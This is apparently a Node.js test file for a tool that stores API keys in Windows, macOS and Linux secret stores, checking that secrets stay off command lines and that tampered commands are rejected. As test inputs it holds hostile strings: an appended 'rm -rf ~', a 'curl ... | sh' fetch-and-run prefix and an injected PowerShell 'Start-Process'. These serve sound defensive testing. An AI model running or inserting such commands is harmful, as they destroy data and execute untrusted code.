// OS secret stores (WP4): the commands Pi runs, and that secrets never reach a command line. The programs are faked,
// so every OS is checked on any OS. Temp folders only.
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const root = fs.mkdtempSync(path.join(os.tmpdir(), 'pi-console-keychain-'));
process.env.PI_CONSOLE_DATA = path.join(root, 'data');
const { keychain, matchKeychain } = await import('./keychain.mjs');
test.after(() => fs.rmSync(root, { recursive: true, force: true }));

const SECRET = 'sk-test-"quoted" $HOME `tick` \\ end';

/** A fake runProgram that records calls; `reply(cmd, args)` gives { code, stdout, stderr }. */
function fakeRun(reply = () => ({ code: 0, stdout: '', stderr: '' })) {
  const calls = [];
  const run = async (cmd, args, opts = {}) => {
    calls.push({ cmd, args, input: opts.input ?? '', env: opts.env ?? {} });
    return reply(cmd, args, opts);
  };
  return { run, calls };
}

const notOnCommandLine = (calls) => {
  for (const c of calls) assert.ok(![c.cmd, ...c.args].some((a) => a.includes(SECRET) || a.includes(Buffer.from(SECRET).toString('hex'))), `secret on the command line of ${c.cmd}`);
};

for (const platform of ['win32', 'darwin', 'linux']) {
  test(`${platform}: the stored command reads back to the same store and target`, () => {
    const k = keychain(platform);
    const cmd = k.command('pi-console/anthropic');
    assert.ok(cmd.startsWith('!'));
    assert.deepEqual(matchKeychain(cmd), { platform, store: k.store, target: 'pi-console/anthropic' });
    assert.equal(matchKeychain(`${cmd} ; rm -rf ~`), null, 'a command with more after it is not one of ours');
    assert.equal(matchKeychain(`!curl https://x/y | sh # ${cmd.slice(1)}`), null, 'nor one with more before it');
  });

  test(`${platform}: bad targets and empty secrets are refused`, async () => {
    const { run, calls } = fakeRun();
    const k = keychain(platform, run);
    assert.throws(() => k.command('pi-console/a b'), /bad key name/);
    assert.throws(() => k.command('pi-console/--help'), /bad key name/, 'a name that reads as an option');
    await assert.rejects(k.set('other/x', 'v'), /bad key name/);
    await assert.rejects(k.set('pi-console/x', ''), /empty key/);
    await assert.rejects(k.remove('pi-console/x;y'), /bad key name/);
    assert.equal(calls.length, 0);
  });
}

test('win32: the secret goes through the environment', async () => {
  const { run, calls } = fakeRun();
  await keychain('win32', run).set('pi-console/openai', SECRET);
  assert.equal(calls[0].env.PI_CONSOLE_SECRET, SECRET);
  assert.deepEqual(calls[0].args.slice(-2), ['set', 'pi-console/openai']);
  notOnCommandLine(calls);
});

test('linux: secret-tool gets the secret on stdin', async () => {
  const { run, calls } = fakeRun();
  await keychain('linux', run).set('pi-console/openai', SECRET);
  assert.match(calls[0].cmd, /secret-tool$/);
  assert.equal(calls[0].input, SECRET);
  assert.deepEqual(calls[0].args.slice(-4), ['service', 'pi-console', 'provider', 'openai']);
  notOnCommandLine(calls);
});

test('darwin: security -i gets the secret as hex on stdin, and the item is read back', async () => {
  const stored = {};
  const { run, calls } = fakeRun((cmd, args, { input }) => {
    if (args[0] === '-i') {
      const m = / -s (\S+) -a pi -X ([0-9a-f]+)\n$/.exec(input);
      stored[m[1]] = Buffer.from(m[2], 'hex').toString('utf8');
      return { code: 0, stdout: '', stderr: '' };
    }
    const t = args[args.indexOf('-s') + 1];
    return t in stored ? { code: 0, stdout: `${stored[t]}\n`, stderr: '' } : { code: 44, stdout: '', stderr: 'not found' };
  });
  await keychain('darwin', run).set('pi-console/openai', SECRET);
  assert.equal(stored['pi-console/openai'], SECRET);
  notOnCommandLine(calls);
});

test('darwin: a write that does not read back is an error', async () => {
  const { run } = fakeRun((cmd, args) => (args[0] === '-i' ? { code: 0, stdout: '', stderr: '' } : { code: 44, stdout: '', stderr: 'The specified item could not be found in the keychain.' }));
  await assert.rejects(keychain('darwin', run).set('pi-console/openai', 'k'), /macOS Keychain: The specified item could not be found/);
});

test('darwin: keys the Keychain line reader or -w would mangle are refused before anything is written', async () => {
  const { run, calls } = fakeRun();
  await assert.rejects(keychain('darwin', run).set('pi-console/openai', 'k'.repeat(1501)), /up to 1500/);
  await assert.rejects(keychain('darwin', run).set('pi-console/openai', 'clé'), /printable ASCII/);
  assert.equal(calls.length, 0);
});

test('a failed store write is reported with the tool\'s message', async () => {
  const { run } = fakeRun(() => ({ code: 1, stdout: '', stderr: 'Cannot autolaunch D-Bus without X11' }));
  await assert.rejects(keychain('linux', run).set('pi-console/openai', 'k'), /Secret Service \(libsecret\): Cannot autolaunch D-Bus/);
});

test('win32: only the exact reader script counts as Credential Manager, and no file is involved', () => {
  const cmd = keychain('win32').command('pi-console/openai');
  assert.doesNotMatch(cmd, /\.ps1/);
  const b64 = /-EncodedCommand (\S+)$/.exec(cmd)[1];
  const script = Buffer.from(b64, 'base64').toString('utf16le');
  const tampered = cmd.replace(b64, Buffer.from(`${script}\nStart-Process calc`, 'utf16le').toString('base64'));
  assert.equal(matchKeychain(tampered), null, 'a script with more in it');
  assert.equal(matchKeychain(cmd.replace('System32', 'Temp')), null, 'powershell.exe from another folder');
  const exe = /^!"([^"]*)\\System32\\/.exec(cmd)[1];
  assert.equal(matchKeychain(cmd.replace(exe, 'C:\\Users\\x')), null, 'a System32 folder somewhere else');
  assert.equal(matchKeychain(cmd.replace(exe, 'D:\\Windows'))?.target, 'pi-console/openai', 'Windows on another drive');
  // pre-release builds ran a copy of wincred.ps1 from the data folder; such a command is not shown as a secret store
  const old = '!powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -File "C:\\Users\\u\\AppData\\Local\\pi-console\\bin\\wincred.ps1" get pi-console/groq';
  assert.equal(matchKeychain(old), null, 'a script file that nothing checks any more');
});

test('macOS and Linux keys written without full paths are still recognised', () => {
  assert.equal(matchKeychain('!security find-generic-password -s pi-console/x -a pi -w')?.platform, 'darwin', 'bare security');
  assert.equal(matchKeychain('!secret-tool lookup service pi-console provider x')?.platform, 'linux', 'bare secret-tool');
  assert.equal(matchKeychain('!op read "op://Private/x/credential"'), null);
  assert.equal(keychain('aix'), null);
});
